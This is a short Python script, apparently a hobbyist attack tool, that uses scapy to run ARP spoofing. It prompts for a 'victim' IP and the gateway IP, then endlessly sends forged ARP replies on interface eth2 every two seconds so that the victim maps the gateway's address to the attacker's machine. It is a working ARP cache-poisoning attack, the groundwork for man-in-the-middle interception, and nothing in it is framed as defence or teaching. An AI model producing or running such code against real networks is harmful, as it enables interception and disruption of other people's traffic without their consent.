from scapy.all import ARP, sendp,Ether

import time



victim_ip = input("inter a victim Internet protocol :: ")
getway_ip = input("inter a getway internet protocol :: ")




while True:

     packet = Ether() / ARP(op=2, pdst=victim_ip, psrc=getway_ip)

     pkt =  sendp(packet, iface="eth2")

     print(f"packet sending {pkt} and {packet}")

     print(f"victim ip :: ",victim_ip)
     time.sleep(2)
